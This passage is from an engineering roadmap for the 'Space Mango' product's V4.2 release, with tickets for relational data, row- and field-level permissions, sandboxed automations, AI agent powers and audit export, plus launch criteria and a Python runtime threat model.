| **`V42-06`** | W2 | **Code Mode Batch Multi-Step Nebula & CSV/Sheet Import-Transform**: allow Nebula to dispatch a single sandboxed script for multi-action requests (*"log 6 items, chart spend, pin it"*) bypassing the 5-step tool cap while routing all writes through host tools + Approval AST; add guided CSV/paste/connector import where the LLM writes a 1-time mapping script to ingest all rows. | `modules/v3/{nebula-orchestrator.js,codemode.js,import-service.js}`, `apps/space-mango-web/src/features/v3-desk/ImportModal.tsx` | 6-item batch command completes in 1 LLM turn; 500-row CSV maps and imports cleanly with preview & rollback. | §7.5.J #1, #4 |
| **`V42-08`** | W2 | **Declarative Agent Powers & Custom Skills (`AppSpec.powers[]`)**: add domain-agnostic `powers[]` schema (`web_search`, `vision_extract`, `scheduled_briefing`, `mcp_server`, `webhook`, `custom_skill`) with explicit permission ceilings (`read` \| `propose_write` \| `auto_write_under_rule`), per-actor credential vault isolation, remix-safe stripping (keeps skill instructions/slots, strips credentials), and dynamic runtime tool injection in `nebula-orchestrator.js` + plain-English Powers toggle UI. | `packages/space-spec/**`, `apps/fluid-workspace/modules/v3/{powers.js,nebula-orchestrator.js,router.js}`, `apps/space-mango-web/src/features/v3-desk/desk/PowersSheet.tsx` | Users toggle Web Research, Vision Scan, Custom Skills, or external MCP/Webhook powers per Space; `read` powers cannot mutate; Remix clones skill definitions with `0` leaked credentials; `0` domain hardcoding. | Extensible Agent Capabilities |
| **`V42-09`** | W2 | **App-Embedded AI Powers (`AppSpec.aiTasks` v2: In-App Content Generation, Image/Row Review & Multimodal Fill)**: extend `SpaceAiTaskDefinition` for multimodal inputs (`record`, `entity_rows`, `doc`, `image_field`, `uploaded_image`) and typed in-app outputs (`generate_content`, `review_feedback`, `extract_fields`, optional budget-gated `generate_image`); add `ai-panel` block to `blockRegistry` (cached in Postgres → `$0-LLM` on reload, explicit Refresh/Apply/Undo) + row/image-field AI action buttons in `table`, `gallery`, and `RowDetailDrawer`. | `packages/space-spec/**`, `apps/fluid-workspace/modules/v3/{ai-task-runtime.js,router.js}`, `apps/space-mango-web/src/features/v3-desk/{blocks/ai-panel/**,RowDetailDrawer.tsx}` | Clicking **Review image** / **Generate** inside any Card runs multimodal AI within `maxCostMicrocents` + `DAILY_AI_BUDGET_MICROCENTS`, strips `hiddenFieldIds`, caches output for `$0-LLM` reloads, and never silently overwrites human data. | Native In-App AI Surfaces |
| **`V42-07`** | W3 | **Enterprise Governance & Audit Export *(Demand-Triggered)***: add paginated `GET /api/v3/spaces/:spaceId/audit/export` (CSV/JSON), explicit Space Staging → Production promotion workflow, and Supabase Auth SAML/SSO tenant configuration hooks. | `modules/v3/router.js`, `apps/space-mango-web/src/features/v3-desk/SettingsGovernance.tsx` | Owner exports tenant-scoped audit logs cleanly; promotion creates immutable revision snapshot; zero cross-tenant leakage. | §7.5.N #5 |

##### Detailed Senior PM Ticket Specifications — Space Mango V4.2 (`V42-01`..`V42-09`)
> *Strict Entry Gate: Every V4.1 CI budget (§7.5.B) and `V41-13` (Code Mode fail-closed sandbox) must be green on `main` before Wave 1 of V4.2 begins.*

---

###### Wave 1 — Relational Data, Granular ACLs & Multi-Entity `$0-LLM` Queries

**`V42-01` — Relational Data (`relation`, `rollup`, and `$0-LLM` `formula` Fields)**
- **Wave:** W1 · **Priority:** P0 (Enterprise Core) · **Owner Role:** Core Schema & Data Engineer · **Dependencies:** `V41-17`, `V41-14`, `V41-08`, `V41-13` · **Unlocks:** §7.5.N #1, §7.5.J #3
- **Product Demand:** Lets teams and businesses build real multi-table apps (*Customers → Orders → Line Items*, *Projects → Tasks → Time Logs*) with automatic totals and computed columns, eliminating flat-tracker limits.
- **Architectural & Structural Demand:** Extends `@space-mango/spec` additively (`fieldId`-immutable) so existing flat Spaces require zero migration; pure formula evaluation runs deterministically without LLM calls or unsafe `eval`.
- **Technical Specification:**
  1. Add 3 field types in `@space-mango/spec`:
     - `relation`: `{ targetEntityId, cardinality: 'one' | 'many', displayFieldId }` (stores array of linked `recordId`s in `values_json[fieldId]`).
     - `rollup`: `{ relationFieldId, targetFieldId, aggregate: 'count' | 'sum' | 'avg' | 'min' | 'max' }`.
     - `formula`: `{ expression: string, returnType: 'number' | 'string' | 'boolean' | 'date' }` evaluated via a tiny **zero-eval recursive-descent AST evaluator inside `@space-mango/spec`** (shared by client & server, `<1ms` per cell — never QuickJS WASM per cell).
  2. Add narrow indexed **`public.space_record_links (space_id, source_record_id, field_id, target_record_id)`** table (eliminating JSONB seq-scans & N+1 hydration storms), reject `rollup` DAG cycles at write time, cap entity scans at `2,000` rows with batched `ANY($1)` SQL rollups, and remap relation IDs in `card-portability.js` & Remix sanitizer.
  3. Add inline `@Record` mention / searchable Relation Picker + read-only Rollup/Formula chips in `RowDetailDrawer.tsx` and `blocks/table`.
- **Owned Files:** `packages/space-spec/**`, `supabase/migrations/202612150000_v42_record_links.sql`, `apps/fluid-workspace/modules/v3/{store/records.js,card-portability.js}`, `apps/space-mango-web/src/features/v3-desk/{RowDetailDrawer.tsx,blocks/**}`
- **Architectural Decision (Locked):** Evaluate `formula` via a tiny **zero-eval recursive-descent AST evaluator inside `@space-mango/spec`** (`<1ms`/cell, shared client+server — never QuickJS WASM per table cell); index relations in a narrow **`space_record_links`** join table (eliminating JSONB seq-scans & N+1 storms); reject `rollup` DAG cycles at **write time** and cap entity scans at `2,000` rows with batched `ANY($1)` SQL rollups.
- **Hard Acceptance Criteria:**
  - [ ] *Customers → Orders → Line Items* test Space links records via inline `@Record` picker, rolls up order totals via `space_record_links` (`ANY($1)` batched SQL), and computes formulas in `<1ms`/cell with `0` LLM calls.
  - [ ] Attempting to save a cyclic `rollup` definition fails validation at write time (`400`); deleting a parent record cleans dangling links safely.
  - [ ] Remixing and copying Cards remaps `targetEntityId` and `relationFieldId` cleanly with `0` leaked private rows.

**`V42-02` — Row-Level (`rowScope`) & Field-Level (`hiddenFieldIds`) Permissions**
- **Wave:** W1 · **Priority:** P0 (Enterprise Security) · **Owner Role:** Security & Data Engineer · **Dependencies:** `V41-08`, `V41-17` · **Unlocks:** §7.5.N #2
- **Product Demand:** Enables multi-role business workspaces where sales reps see only their own leads, store managers see only their branch, and sensitive columns (e.g. `cost_price`, `margin`) stay invisible to staff.
- **Architectural & Structural Demand:** Enforces least-privilege at the **database + API projection boundary** — never client-side hiding — across REST, Living Doc embeds, CSV exports, Code Mode Analyst, and Tier-B widgets.
- **Technical Specification:**
  1. Extend `@space-mango/spec` entity/card permissions with declarative `rowScope` (`'all' | 'own_records' | { fieldId, operator: 'eq', actorAttr: 'userId' | 'email' | 'department' }`) and per-role `hiddenFieldIds: string[]`.
  2. Additive migration `supabase/migrations/202612150001_v42_row_field_acl.sql` storing actor attributes on `space_members.attributes_json`, adding `(space_id, entity_id, created_by)` index, and enforcing `rowScope` in both Node store and single-transaction `SET LOCAL` Supavisor RLS.
  3. Add a shared **`hiddenFieldIds` taint check** in `@space-mango/spec` so `redactRestrictedDocEmbeds`, `rollup`/`formula` hydration, `groupByFieldId`/`joinEntityId`, CSV exports, Analyst, Tier-B widgets, and `V42-09` `extract_fields` cannot read, aggregate, or infer hidden columns; reject writes targeting hidden fields with `403`.
  4. Expose calm plain-English controls + a **"Preview as Member"** live toggle in `ShareSheet.tsx` (*"Only see items they added"*, *"Hide specific columns"*).
- **Owned Files:** `packages/space-spec/**`, `supabase/migrations/202612150001_v42_row_field_acl.sql`, `apps/fluid-workspace/modules/v3/{store/**,router.js,codemode.js}`, `apps/space-mango-web/src/features/v3-desk/desk/ShareSheet.tsx`
- **Architectural Decision (Locked):** Enforce `rowScope` in **both** the Node store layer and single-transaction `SET LOCAL` Supavisor RLS (indexed by `(space_id, entity_id, created_by)`), and enforce a shared **`hiddenFieldIds` taint check** in `@space-mango/spec` across embeds, rollups, formulas, grouped queries, Analyst, widgets, and `extract_fields` so hidden columns can never be inferred.
- **Hard Acceptance Criteria:**
  - [ ] Security test verifies a `member` cannot read, filter, sort, aggregate, export, or infer `hiddenFieldIds` (via `rollup`/`formula`/`groupBy`/embeds/Analyst/Tier-B widgets) or out-of-scope rows, and writes targeting hidden fields return `403`.
  - [ ] `owner` retains full visibility, can toggle scopes without data loss, and can verify member visibility via the **"Preview as Member"** toggle in `ShareSheet.tsx`.
  - [ ] `store.contract.test.js` passes `rowScope` and `hiddenFieldIds` parity on both in-memory and Postgres stores.

**`V42-03` — Multi-Entity Group-By & Date-Bucket Declarative Queries**
- **Wave:** W1 · **Priority:** P1 · **Owner Role:** Backend Data Engineer · **Dependencies:** `V42-01` · **Unlocks:** §7.5.N #4
- **Product Demand:** Powers executive dashboards (weekly revenue by category, branch comparisons, linked order breakdowns) instantaneously at `$0-LLM` instead of spinning up async Code Mode jobs.
- **Architectural & Structural Demand:** Keeps declarative queries fast (`<100ms`) and index-friendly in Postgres while maintaining 100% parity in the in-memory contract store.
- **Technical Specification:**
  1. Extend `SpaceQueryDefinition` in `@space-mango/spec` with optional `groupByFieldId`, `dateBucket: 'day' | 'week' | 'month'`, and `joinEntityId` (via a declared `relation` field).
  2. Implement deterministic grouped/bucketed query execution in `modules/v3/store/records.js` (Postgres + in-memory parity) respecting `V42-02` `rowScope` and `hiddenFieldIds`.
  3. Update `blocks/chart` and `blocks/metric-row` to consume grouped series directly and expose `dateBucket` as 1-click **Day | Week | Month** pills on charts (zero admin config).
- **Owned Files:** `packages/space-spec/**`, `apps/fluid-workspace/modules/v3/store/records.js`, `apps/space-mango-web/src/features/v3-desk/blocks/{chart/**,metric-row/**}`
- **Architectural Decision (Locked):** Execute `groupByFieldId`, `dateBucket`, and `joinEntityId` (over `space_record_links`) deterministically in Postgres (`<= 2,000` row scan cap) with 1-click **Day | Week | Month** chart pills (zero admin config UI), falling back to Code Mode Analyst only for ad-hoc multi-hop scripts.
- **Hard Acceptance Criteria:**
  - [ ] Grouped weekly-spend and joined customer-order charts render in `<100ms` with `0` LLM calls and pass `store.contract.test.js` on both stores.
  - [ ] Any query referencing a caller's `hiddenFieldIds` is rejected/stripped by the shared field-taint check (`V42-02`).
  - [ ] Clicking **Day | Week | Month** pills on a chart re-buckets live data deterministically without LLM calls.

---

###### Wave 2 — Complex-App Builder & Code Mode "Space Agents"

**`V42-04` — 2-Pass Layered Builder (`Scaffold → Hydrate`) for Complex Spaces**
- **Wave:** W2 · **Priority:** P1 · **Owner Role:** AI Runtime & Builder Engineer · **Dependencies:** `V41-14`, `V41-12`, `V42-01` · **Unlocks:** §7.5.N §2
- **Product Demand:** Makes building complex 4+ table / 8-card business suites just as fast, calm, and reliable as a 1-card personal tracker — with `<2s` first paint on the Desk.
- **Architectural & Structural Demand:** Caps every individual LLM generation call at `~300–600` output tokens so DeepSeek-class models maintain `>= 90%` first-pass schema validity even on enterprise-scale Spaces.
- **Technical Specification:**
  1. Add complexity classifier in `builder.js`: simple goals (`<= 2` entities) continue 1-shot; complex goals (`>= 3` entities, relations, or automations) execute **2-Pass Layered Build**:
     - **Pass 1 (`Scaffold`, `~300` tokens):** Emits Space metadata, `entities` (with `relation` fields), and named, icon-badged `cards[]` shells → commits immediately so Living Tiles paint `<2s` with soft pop-in hydration (never empty wireframes).
     - **Pass 2 (`Hydrate`, `~300–500` tokens/Card, capped at **max concurrency `3`**):** Populates each Card's block tree (from `blockRegistry`), `queries`, `approvalRules`, and `automations[]` via `AppSpecDiff` against locked Pass-1 IDs.
  2. Add 10 complex multi-entity enterprise prompts to `evals/complex-apps/` (`V41-12` harness).
- **Owned Files:** `apps/fluid-workspace/modules/v3/{builder.js,subagent-runtime.js}`, `evals/complex-apps/**`
- **Architectural Decision (Locked):** Trigger 2-Pass Layered Build (`Scaffold → Hydrate`) strictly on complex prompts (`>= 3` entities or relations/automations), cap Pass-2 parallel Hydrate concurrency at **`3`** (protecting Supavisor & Vercel `waitUntil`), and paint named, icon-badged Living Tiles on Pass 1 (never blank wireframes).
- **Hard Acceptance Criteria:**
  - [ ] 10-card / 4-entity enterprise eval suite achieves `>= 90%` first-pass valid Spaces on DeepSeek-class model, every individual LLM call emits `<= 700` output tokens, and Pass-1 named/icon-badged tiles paint in `<2s`.
  - [ ] Pass-2 Hydrate concurrency never exceeds `3` simultaneous jobs per Space; simple `<= 2`-entity prompts remain 1-shot.

**`V42-05` — Code Mode Saved Automations (`AppSpec.automations[]` — "Space Agents")**
- **Wave:** W2 · **Priority:** P0 (Differentiator) · **Owner Role:** Agent Runtime & Security Engineer · **Dependencies:** `V41-13`, `V42-01`, `V42-02` · **Unlocks:** §7.5.N #3, §7.5.J #2
- **Product Demand:** Delivers the *"Agents"* half of *"Apps & Agents"*: users describe a rule once (*"When stock drops below 5, add it to the shopping list"*, *"Every Monday summarize last week's spend"*), and their Space runs it automatically forever at **`$0-LLM` per run**.
- **Architectural & Structural Demand:** Automations live versioned inside `AppSpec.automations[]` (diffable, rollback-able, remixable), execute strictly inside the `V41-13` fail-closed QuickJS sandbox, route all sensitive writes through Approval AST, and carry hard loop/quota/kill-switch guards.
- **Technical Specification:**
  1. Extend `@space-mango/spec` with `SpaceAutomationSpec`: `{ id, name, trigger: { kind: 'record.created' | 'record.updated' | 'schedule' | 'threshold', entityId?, cron? }, script, enabled, maxRunsPerDay }`.
  2. Additive migration `supabase/migrations/202612150002_v42_automations.sql`: `public.automation_runs (id, tenant_id, space_id, automation_id, causation_depth int DEFAULT 0, status, duration_ms, error_text, created_at)` + RLS + Supabase **`pgmq` + `pg_cron`** durable queue/scheduler for `schedule` and async event runs.
  3. Build `modules/v3/automations.js`: static script validator, **persisted `causation_depth` loop guard (`maxTriggerDepth: 2` across stateless Vercel invocations)**, **`runAs: 'trigger_actor'`** on `record.*` events (preventing members from triggering owner credentials), `batchMode: true` coalescing during bulk CSV imports, per-day run quota with visible calm UI status badge, kill switch (`ENABLE_SPACE_AUTOMATIONS`, default `false` until evals pass), and **"When → Then"** cards with **"Test on last item"** dry-run preview. Remix sanitizer flags/strips hardcoded `recordId`s.
- **Owned Files:** `packages/space-spec/**`, `supabase/migrations/202612150002_v42_automations.sql`, `apps/fluid-workspace/modules/v3/{automations.js,codemode.js,store/**}`, `apps/fluid-workspace/test/automations.test.js`
- **Architectural Decision (Locked):** Run scheduled and async automations through **Supabase `pgmq` + `pg_cron`** (never relying on ephemeral `waitUntil` timers), persist **`causation_depth`** on `automation_runs` across stateless Vercel invocations (`maxTriggerDepth: 2`), enforce **`runAs: 'trigger_actor'`** on `record.*` events (blocking confused-deputy credential escalation), coalesce bulk imports (`batchMode: true`), and present automations as **"When → Then"** cards with **"Test on last item"** dry-run.
- **Hard Acceptance Criteria:**
  - [ ] Stock-threshold trigger creates shopping-list record deterministically at `$0-LLM` per trigger; Approval-guarded writes pause in Cross-Space Owner Inbox.
  - [ ] Infinite trigger cycle (`A → B → A`) across separate HTTP/worker invocations halts cleanly at persisted `causation_depth = 2`; `batchMode: true` CSV import does not stampede per-row triggers.
  - [ ] A `member` triggering a `record.created` automation cannot execute owner `configRef` credentials (`runAs: 'trigger_actor'`); hitting `maxRunsPerDay` surfaces a calm UI badge; Remix strips hardcoded `recordId`s; all `V41-13` sandbox escape tests pass 100%.

**`V42-06` — Split Delivery: (a) Drop-Anything CSV/Sheet Import *(V4.2 W1)* & (b) Code Mode Batch Nebula *(V4.2 W2)***
- **Wave:** `V42-06a` in W1 (High-leverage Day-0 activation) · `V42-06b` in W2 · **Priority:** P1 · **Owner Role:** AI Runtime & Full-Stack Engineer · **Dependencies:** `V41-13`, `V41-08` · **Unlocks:** §7.5.J #1, #4
- **Product Demand:** Dropping a CSV/spreadsheet or pasting rows directly onto the Desk spawns a populated `$0-LLM` Space in seconds (zero heavy modal friction), while `run_batch_script` lets users execute multi-action requests (*"Log 6 expenses, chart spend, pin it"*) in one turn.
- **Architectural & Structural Demand:** Uses 1-shot Code Mode script synthesis to execute deterministic row transformations (`batchMode: true` so bulk inserts don't stampede `V42-05` automations) and multi-tool batches.
- **Technical Specification:**
  1. **`V42-06a` (W1) — Drop-Anything CSV/Paste Import (`modules/v3/import-service.js` + Desk drop zone):** Accepts CSV/paste (`<= 5 MiB`), samples first 5 rows for LLM to generate a 1-time pure JS column-mapping function, previews first 10 transformed rows inline, and bulk-inserts in one Postgres transaction (`batchMode: true`, 1-click Undo).
  2. **`V42-06b` (W2) — `run_batch_script` (`modules/v3/tools/run-batch-script.js`):** Allows Nebula to emit a single bounded QuickJS script invoking caller-scoped host tools (`upsert_records`, `query_records`, `manage_desk`) with **in-memory `dryRun` validation** (schema + Approval AST + RLS) before committing writes and a `<= 4 KiB` summary output cap.
- **Owned Files:** `apps/fluid-workspace/modules/v3/{tools/run-batch-script.js,import-service.js,router.js}`, `apps/space-mango-web/src/features/v3-desk/desk/DropImportOverlay.tsx`
- **Architectural Decision (Locked):** Split into **`V42-06a` (W1 — Drop-Anything CSV/Paste Import on the Desk, zero heavy modal)** and **`V42-06b` (W2 — `run_batch_script` with in-memory `dryRun` + `<= 4 KiB` output cap)**; bulk inserts always set `batchMode: true` to prevent `V42-05` automation stampedes.
- **Hard Acceptance Criteria:**
  - [ ] (`V42-06a`) Dropping/pasting a 500-row CSV onto the Desk generates a 1-time mapping script, previews 10 rows inline, imports in `<2s` (`batchMode: true`), and rolls back cleanly on 1-click Undo.
  - [ ] (`V42-06b`) A 6-item log + chart + pin command completes in `1` LLM turn via `run_batch_script` with in-memory `dryRun` validation, Approval AST/RLS enforcement, and `<= 4 KiB` summary output.

---

**`V42-08` — Declarative Agent Powers & Custom Skills (`AppSpec.powers[]` + Dynamic Web/Vision/MCP Powers)**
- **Wave:** W2 · **Priority:** P1 (Extensible Agent Capabilities) · **Owner Role:** Agent Platform & Security Engineer · **Dependencies:** `V41-18`, `V41-13`, `V42-05` · **Unlocks:** User-Grantable Special Powers (Zero Domain Hardcoding)
- **Product Demand:** Lets users grant Nebula or any individual Space specialized, domain-agnostic powers on demand — such as live Web Research, Vision/Document Scanning (turning photos of receipts, invoices, or whiteboards into structured rows), Proactive Briefings, custom plain-English Skills/Playbooks, or plug-in external MCP/Webhook tools — with clear plain-English controls (*Read only* / *Asks before acting*) and 1-click remixability.
- **Architectural & Structural Demand:** Models all special powers through one unified, extractable `AppSpec.powers[]` contract in `@space-mango/spec` + `modules/v3/powers.js` runtime injector, enforcing strict permission ceilings, SSRF/egress guards, per-actor encrypted credentials, and zero hardcoded domain logic.
- **Technical Specification:**
  1. Extend `@space-mango/spec` with `SpacePowerSpec`: `{ id, kind: 'web_search' | 'vision_extract' | 'scheduled_briefing' | 'mcp_server' | 'webhook' | 'custom_skill', scope: 'personal' | 'space', label, enabled, permissionLevel: 'read' | 'propose_write' | 'auto_write_under_rule', instruction?, targetEntityIds?, configRef? }`.
  2. Build `modules/v3/powers.js` to dynamically attach only **enabled, caller-authorized** powers as Vercel AI SDK tools (and bounded `custom_skill` instructions) during `runNebulaTurn` and `automations.js` runs:
     - `web_search`: read-only web lookup with rate/token caps (`V41-03`).
     - `vision_extract`: structured image/PDF extraction (`<= 5 MiB`) directly into target entity schemas via `generateObject` + user preview/Approval AST.
     - `mcp_server` / `webhook` *(tucked under an "Advanced" drawer, demand-triggered)*: caller-owned encrypted endpoint/credentials (`connector_credentials`), **pre-connect resolved-IP SSRF check + `redirect: 'manual'`** (blocks DNS rebinding & 3xx redirects), timeout `<= 10s`, restricted to creator-owned `schedule` or explicit user invocations (never member-triggered `record.*` events).
     - `custom_skill`: plain-English playbook scoped to the Space (never overrides ACLs or security policies).
  3. Update Remix sanitizer in `@space-mango/spec` so *"Make it yours"* preserves `custom_skill` instructions and disabled power slots while stripping `100%` of owner `configRef` credentials and private webhook URLs.
  4. Surface core powers (`Web`, `Scan`, `Playbook`) as tappable pills on the Card/Chat bar, with `mcp_server`/`webhook` under an *"Advanced"* drawer in `desk/PowersSheet.tsx` (zero `"MCP"` jargon).
- **Owned Files:** `packages/space-spec/**`, `apps/fluid-workspace/modules/v3/{powers.js,nebula-orchestrator.js,router.js}`, `apps/space-mango-web/src/features/v3-desk/desk/PowersSheet.tsx`, `apps/fluid-workspace/test/powers.test.js`
- **Architectural Decision (Locked):** Ship consumer-calm core powers (**Web Research**, **Vision Scan**, **Custom Skills**) as tappable pills first and tuck **external `mcp_server` / `webhook`** behind an *"Advanced"* drawer; enforce **pre-connect resolved-IP SSRF checks + `redirect: 'manual'`** (blocking DNS rebinding & 3xx redirects) and forbid member-triggered event automations from invoking owner `configRef` credentials.
- **Hard Acceptance Criteria:**
  - [ ] Enabling `web_search`, `vision_extract`, or `custom_skill` dynamically activates that capability in Nebula for the authorized Space; disabling removes it immediately.
  - [ ] A `read`-scoped power cannot invoke write endpoints; `propose_write` always pauses in `action_card` / Approval Inbox; DNS-rebinding, private-IP, and HTTP 3xx redirect SSRF webhook attempts are blocked (`400`/`403`).
  - [ ] Remixing a Space with Powers clones skill instructions cleanly with `0` leaked credentials or private endpoints; `0` hardcoded app categories anywhere in `powers.js` or `@space-mango/spec`.

---

**`V42-09` — App-Embedded AI Powers (`AppSpec.aiTasks` v2: In-App Content Generation, Image/Row Review & Multimodal Fill)**
- **Wave:** W2 · **Priority:** P1 (Native In-App AI Surfaces) · **Owner Role:** Full-Stack AI & Block SDK Engineer · **Dependencies:** `V41-03`, `V41-14`, `V41-06`, `V42-02` · **Unlocks:** AI-Native Blocks & Image Review Inside Any App
- **Product Demand:** Brings AI directly *inside* Space Cards and Living Docs (not just in Chat) — so any Space can have an AI-generated summary/draft block, a 1-click **"Review image"** action on any photo/gallery item (feedback, checklist, quality check, captioning), or **"Fill from photo/text"** on any row, all with calm `Apply | Regenerate | Undo` controls and zero silent overwrites.
- **Architectural & Structural Demand:** Builds purely declaratively on `AppSpec.aiTasks` and the `defineBlock` registry (`@space-mango/spec`), keeping daily reloads **`$0-LLM`** via Postgres output caching, enforcing actor-scoped ACLs (`hiddenFieldIds` stripped before prompt assembly), and reusing the `V41-03` budget limiter.
- **Technical Specification:**
  1. Extend `SpaceAiTaskDefinition` in `@space-mango/spec` with:
     - `inputBindings`: array of `{ kind: 'record' | 'entity_rows' | 'doc' | 'image_field' | 'uploaded_image' | 'user_prompt', entityId?, fieldId?, docId? }` (`<= 5 MiB` image limit).
     - `outputMode`: `'generate_content' | 'review_feedback' | 'extract_fields' | 'generate_image' | 'suggest_patch'`.
     - `trigger`: `'manual_click'` (default) or `'on_image_upload'` (explicit opt-in), plus `maxCostMicrocents` ceiling.
  2. Add **`ai-panel`** block (`embeddableInDoc: true`) to `blockRegistry` (`blocks/ai-panel/`): renders cached generated content or structured review feedback (`$0-LLM` on every page load) with calm **Generate / Refresh**, **Apply**, and **Undo** actions.
  3. Add declarative `aiTaskIds?: string[]` plus ad-hoc **"Sparkle Anywhere"** (1-click *Review image* / *Fill details* on any row or `image` field without pre-wiring) in `table`, `gallery`, `kanban`, and `RowDetailDrawer`.
  4. Additive migration `supabase/migrations/202612150003_v42_ai_task_cache.sql` for cached `ai-panel` outputs (cleared on Remix). Upgrade `resources/ai-task-runtime.js` to handle multimodal vision inputs (Supabase Storage paths only — reject arbitrary external `http(s)` URLs; unified signed media delivery with `V41-01`), enforce `V41-03` rate limits on `on_image_upload`, strip caller-restricted `hiddenFieldIds` (`V42-02`) before invoking the LLM, and route `extract_fields` writes through preview + Approval AST. Optional `generate_image` stays gated behind `ENABLE_V42_APP_AI_PANELS`.
- **Owned Files:** `packages/space-spec/**`, `supabase/migrations/202612150003_v42_ai_task_cache.sql`, `apps/fluid-workspace/resources/ai-task-runtime.js`, `apps/fluid-workspace/modules/v3/router.js`, `apps/space-mango-web/src/features/v3-desk/{blocks/ai-panel/**,blocks/gallery/**,RowDetailDrawer.tsx}`, `apps/fluid-workspace/test/ai-tasks.test.js`
- **Architectural Decision (Locked):** Persist `ai-panel` outputs in dedicated `202612150003_v42_ai_task_cache.sql` (cleared on Remix) for `$0-LLM` reloads; allow ad-hoc **"Sparkle Anywhere"** review/fill on any row or `image` field; restrict `image_field` inputs strictly to Supabase Storage paths (unified signed media delivery with `V41-01`, rejecting arbitrary `http(s)` URLs); rate-limit `on_image_upload` under `V41-03`; gate `generate_image` behind `ENABLE_V42_APP_AI_PANELS`.
- **Hard Acceptance Criteria:**
  - [ ] `ai-panel` block renders cached content from Postgres on reload with `0` LLM calls; clicking **Refresh** regenerates and caches cleanly with `Apply | Undo`; Remix clears cached outputs.
  - [ ] Clicking **Review image** / **Sparkle** on any `image` field, `gallery` card, or table row analyzes the Supabase Storage image (`<= 5 MiB`, external `http(s)` URLs rejected) and returns structured feedback or previewable field values (respecting Approval AST).
  - [ ] `hiddenFieldIds` (`V42-02`) are never included in AI task prompts or writable by `extract_fields`; exceeding `maxCostMicrocents` or `DAILY_AI_BUDGET_MICROCENTS` returns calm budget copy.
  - [ ] Works identically inside Card views and embedded via `/` inside Living Docs, with `0` domain-specific hardcoding.

---

###### Wave 3 — Demand-Triggered Enterprise Governance

**`V42-07` — Enterprise Governance, Audit Log Export & Staging → Production Promotion**
- **Wave:** W3 *(Demand-Triggered by Paid Enterprise Accounts)* · **Priority:** P2 · **Owner Role:** Platform & Security Engineer · **Dependencies:** `V42-02` · **Unlocks:** §7.5.N #5
- **Product Demand:** Meets compliance and change-management requirements for larger teams adopting Space Mango for mission-critical workflows.
- **Architectural & Structural Demand:** Builds directly on existing `audit_logs`, immutable `space_revisions`, and Supabase Auth SAML/SSO without introducing separate enterprise forks.
- **Technical Specification:**
  1. Add **keyset-cursor paginated** `GET /api/v3/spaces/:spaceId/audit/export?format=csv|json&cursor=...` (strictly `owner`-only, tenant-scoped — never `OFFSET`).
  2. Expose existing `space_revisions` as calm **Snapshots / Restore**; defer full Staging → Production promotion UI and Supabase Auth Enterprise SAML (`SettingsGovernance.tsx`) strictly until paid enterprise contracts trigger them.
- **Owned Files:** `apps/fluid-workspace/modules/v3/router.js`, `apps/space-mango-web/src/features/v3-desk/SettingsGovernance.tsx`
- **Architectural Decision (Locked):** Use **keyset cursor pagination (`created_at, id`)** for audit exports (never `OFFSET`); expose existing `space_revisions` as calm **Snapshots / Restore** and defer full Staging→Prod UI & Enterprise SAML strictly until paid enterprise contracts trigger them.
- **Hard Acceptance Criteria:**
  - [ ] Owner exports tenant-scoped audit logs (CSV & JSON) via keyset cursor pagination; non-owners receive `403`; zero cross-tenant records ever leak.
  - [ ] Snapshots / Restore creates an immutable revision snapshot and supports instant 1-click rollback.

---

### 7.7 Consumer Launch Readiness — P0 (`#32`)

Consumer-first adoption is the current product strategy. The plumbing-company pilot is a demand signal, not the sole product wedge. Before broad public launch, issue #32 requires evidence for:

- The consumer journey from first prompt through usable Space, first meaningful action, return visit, and durable saved data; include clarification, retry, cancel, and recoverable failure paths.
- Representative everyday personal, household, and creator requests: correct capability bundle and block routing, nested composition, rendered fidelity, and completion of the requested workflow. Report misses by intent; aggregate scores must not conceal critical failures.
- Privacy and data integrity in the release configuration: authorization boundaries, sharing/revocation, persistence across reload and app revision, and no cross-Space access.
- Release reliability and cost controls, with documented budgets, verified telemetry, and no unresolved critical/high severity security, data-loss, authorization, or core-journey defects.
- A bounded real-consumer cohort with a pre-agreed success threshold, funnel evidence, failure interviews, and explicit go/no-go. Synthetic personas support QA but do not count as adoption evidence.

The release test matrix must name each gate's method, environment, owner, evidence, and result. Complete the applicable automated, live browser, database audit, hotfix, and append-only QA gates in this document and root `AGENTS.md`. The app-private Python runtime P0s (#4 and #17–21) are launch blockers only if generated Python features are in the launch promise. The portable snapshot of all open issue scope and acceptance criteria is [docs/AI_STUDIO_SCOPE_HANDOFF.md](docs/AI_STUDIO_SCOPE_HANDOFF.md); GitHub issues remain the live status record.

#### 7.7.1 App-Private Python Runtime ADR & Execution Contract — P0 (`#4`, Locked)

**Status:** Locked & Approved for Wave Implementation (`#17`–`#21`)  
**Scope:** Hidden, per-Space Python compute substrate allowing authorized builders (Owner/Editor via Nebula/Builder) to author, execute, preview, and promote versioned Python-backed app features while consumers see **only ordinary validated typed app blocks** — never notebooks, source code, raw logs, or execution controls.

##### 1. Runtime Architecture Comparison (Current Google Cloud Stack vs. Legacy Stack)
- **Current Production Stack:** Google Cloud Run (`apps/fluid-workspace/server.js`) + Google Cloud SQL PostgreSQL (`src/db/schema.ts`, Drizzle ORM) + Firebase Authentication + Cloud Firestore Realtime.
- **Selected Sandbox Boundary:** **One-run Ephemeral Isolated Sandbox** — Cloud Run Jobs / gVisor ephemeral container execution in production, paired with a strict isolated OS-process/container sandbox adapter (`apps/fluid-workspace/modules/v3/runtime-sandbox.js`) for local/CI verification that enforces identical ceilings, scrubbed environment, deny-all network policy, and fail-closed cancellation.
- **Explicitly Rejected Alternatives:**
  - *In-process `eval`/Python bridge or shared persistent worker*: Rejected — violates tenant memory/filesystem isolation and risks host secret exfiltration.
  - *Direct database connection from inside Python*: Rejected — violates least privilege and bypasses Space ACLs and Approval AST.
  - *General-purpose notebook UI exposed to app end users*: Rejected — violates Space Mango's consumer-calm boundary.

##### 2. Threat Model & Ownership Matrix

| Asset | System Owner | Access Policy | Retention Policy |
|---|---|---|---|
| **Python Artifact Source & SHA-256 Hash** | Space (`space_runtime_artifacts`, derived from server auth context — client `space_id` ignored) | Owner/Editor read/write; Member/Viewer/Public `403` denied | Immutable versions retained until Space deletion |
| **Input Record Snapshot** | Dispatcher (`runtime-boundary.js`) | Field-filtered, caller-authorized revision snapshot only (`<= 5 MiB`); zero live DB credentials or host secrets | Purged automatically within **7 days** (`snapshot_expires_at`) |
| **Run Metadata, Status & Audit Receipt** | Dispatcher (`space_runtime_runs`) | Owner/Editor inspect; Consumer hidden | Retained **30 days** (`logs_expires_at`) |
